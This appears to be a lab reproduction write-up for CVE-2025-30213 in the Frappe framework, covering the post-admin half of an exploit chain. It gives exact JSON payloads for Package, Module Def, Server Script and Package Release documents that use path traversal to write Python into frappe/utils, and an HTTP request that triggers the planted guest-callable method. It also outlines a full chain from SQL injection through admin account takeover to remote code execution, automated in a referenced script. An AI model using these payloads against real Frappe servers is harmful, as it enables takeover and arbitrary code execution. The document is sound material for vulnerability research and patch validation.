# Second Half Reproduction: Admin to RCE via CVE-2025-30213

This note documents the validated post-admin path to code execution on the same local Frappe `v15.47.0` lab. It starts from an authenticated admin session and ends with a callable method under `frappe.utils.<fresh>.pwn`.

The working path is:

1. Get an admin session.
2. Create a benign `Package`.
3. Create a custom `Module Def` whose `module_name` traverses out of `sites/<site>/packages/<package>/`.
4. Create a `Server Script` whose `name` is chosen so export writes to a Python import path.
5. Create a `Package Release` with `publish=1`.
6. Call the newly written `/api/method/frappe.utils.<fresh>.pwn`.

The important correction is that the traversal belongs in `Module Def.module_name`, not `Package.package_name`. A hostile `package_name` breaks package metadata export before the useful write occurs.

## Relevant Code Paths

The behavior below was traced through these Frappe source paths:

- `frappe/frappe/core/doctype/package_release/package_release.py`
- `frappe/frappe/modules/export_file.py`
- `frappe/frappe/core/doctype/server_script/server_script.py`
- `frappe/frappe/__init__.py`

## Why the Export Path Works

When `Package Release.validate()` sees `publish=1`, it calls `export_files()`. That export path iterates documents linked to the package's modules and eventually reaches `export_doc()`, then `write_document_file()`.

The important path construction is:

```python
create_folder(module, doc.doctype, doc.name, ...)
module_path = get_custom_module_path(module)
folder = os.path.join(module_path, scrub(dt), scrub(dn))
with open(os.path.join(folder, fname + "." + extn), "w+")
```

Two details matter:

- `scrub()` does not strip `../`
- For `Server Script`, package export writes the `script` field as a `.py` file

That means attacker-controlled values can influence where exported Python lands on disk.

## Practical Constraints

### 1. `package_name` must stay benign

`Package Release.export_package_files()` also writes package metadata such as:

- `README.md`
- `LICENSE.md`
- `<package_name>.json`

under `frappe.get_site_path("packages", package.package_name, ...)`.

If `package_name` itself contains traversal, this stage fails before the useful Python export happens. The stable variant is:

- Benign `package_name`
- Malicious `module_name`

### 2. Use fresh names

Reusing the same leaf under `frappe.utils` can collide with Python import caching and make repeated runs look inconsistent. The stable approach uses a fresh module leaf every time.

### 3. Target `__init__.py`

Writing a sibling file like `frappe/utils/zzrce.py` is less reliable because export also creates `frappe/utils/zzrce/__init__.py`, and Python will import the package directory first. The clean target is:

```text
apps/frappe/frappe/utils/<fresh>/__init__.py
```

## Validated Working Layout

For a fresh leaf such as `zzrce_deadbeef`, the working values are:

- `Package.name = zz-safe-pkg-deadbeef`
- `Package.package_name = zzsafe_deadbeef`
- `Module Def.module_name = ../../../../apps/frappe/frappe/utils/zzrce_deadbeef`
- `Server Script.name = ../../zzrce_deadbeef/__init__`

That combination writes the server-script payload to:

```text
apps/frappe/frappe/utils/zzrce_deadbeef/__init__.py
```

The resulting trigger becomes:

```text
/api/method/frappe.utils.zzrce_deadbeef.pwn
```

## Step-by-Step Reproduction

### Step 1: Get an Admin Session

This was validated through the first-half chain described in [`first-half-chain-repro.md`](./first-half-chain-repro.md). In the local lab the resulting account was:

- `admin@local.host`

### Step 2: Fetch a CSRF Token

Read `/app` with the authenticated admin session and extract:

```html
frappe.csrf_token = "<token>"
```

The admin-side document creation steps below require that token.

### Step 3: Create a Benign `Package`

Example payload:

```json
{
  "doctype": "Package",
  "name": "zz-safe-pkg-deadbeef",
  "package_name": "zzsafe_deadbeef",
  "readme": "# zz-safe-pkg-deadbeef"
}
```

The package metadata must stay clean enough for export to complete.

### Step 4: Create a Malicious Custom `Module Def`

Example payload:

```json
{
  "doctype": "Module Def",
  "module_name": "../../../../apps/frappe/frappe/utils/zzrce_deadbeef",
  "custom": 1,
  "package": "zz-safe-pkg-deadbeef",
  "app_name": "frappe"
}
```

This causes package export to treat the module path as:

```text
sites/<site>/packages/zzsafe_deadbeef/../../../../apps/frappe/frappe/utils/zzrce_deadbeef
```

which resolves to:

```text
apps/frappe/frappe/utils/zzrce_deadbeef
```

### Step 5: Create a `Server Script` That Lands on `__init__.py`

Example payload:

```json
{
  "doctype": "Server Script",
  "name": "../../zzrce_deadbeef/__init__",
  "module": "../../../../apps/frappe/frappe/utils/zzrce_deadbeef",
  "script_type": "DocType Event",
  "reference_doctype": "User",
  "doctype_event": "Before Save",
  "script": "import frappe\n\n@frappe.whitelist(allow_guest=True)\ndef pwn():\n    return \"ok\"\n"
}
```

Why this `name` matters:

- Package export uses `doc.name` as both a directory component and a filename stem.
- With this traversal, the final write resolves to `apps/frappe/frappe/utils/zzrce_deadbeef/__init__.py`.

### Step 6: Publish a `Package Release`

Use explicit non-zero version fields to avoid local `set_version()` oddities during testing.

Example payload:

```json
{
  "doctype": "Package Release",
  "package": "zz-safe-pkg-deadbeef",
  "publish": 1,
  "major": 1,
  "minor": 1,
  "patch": 123456
}
```

Publishing the release writes the exported Python payload to disk.

### Step 7: Trigger the New Method

Request:

```http
GET /api/method/frappe.utils.zzrce_deadbeef.pwn
```

Example response:

```json
{"message":"ok"}
```

## Validation Notes

The successful live validation used a fresh `frappe.utils.<fresh>` leaf each run and confirmed the written file on disk under:

```text
/home/frappe/frappe-bench/apps/frappe/frappe/utils/<fresh>/__init__.py
```

The public endpoint then returned the expected method output, for example:

```json
{"message":"ok"}
```

## Bottom Line

Starting from an admin session, `CVE-2025-30213` can be used to export attacker-controlled Python into `frappe/utils` and expose a callable whitelisted method. Combined with the first half of the chain, the end-to-end path is:

1. Low-privileged authenticated `Website User`
2. `search_widget` SQLi
3. Public reset of `admin@local.host`
4. Token extraction from `tabEmail Queue`
5. `update_password()` admin takeover
6. `Package` + `Module Def` + `Server Script` + `Package Release`
7. Public call to `frappe.utils.<fresh>.pwn`

The full chain is automated in [`solve.py`](./solve.py).
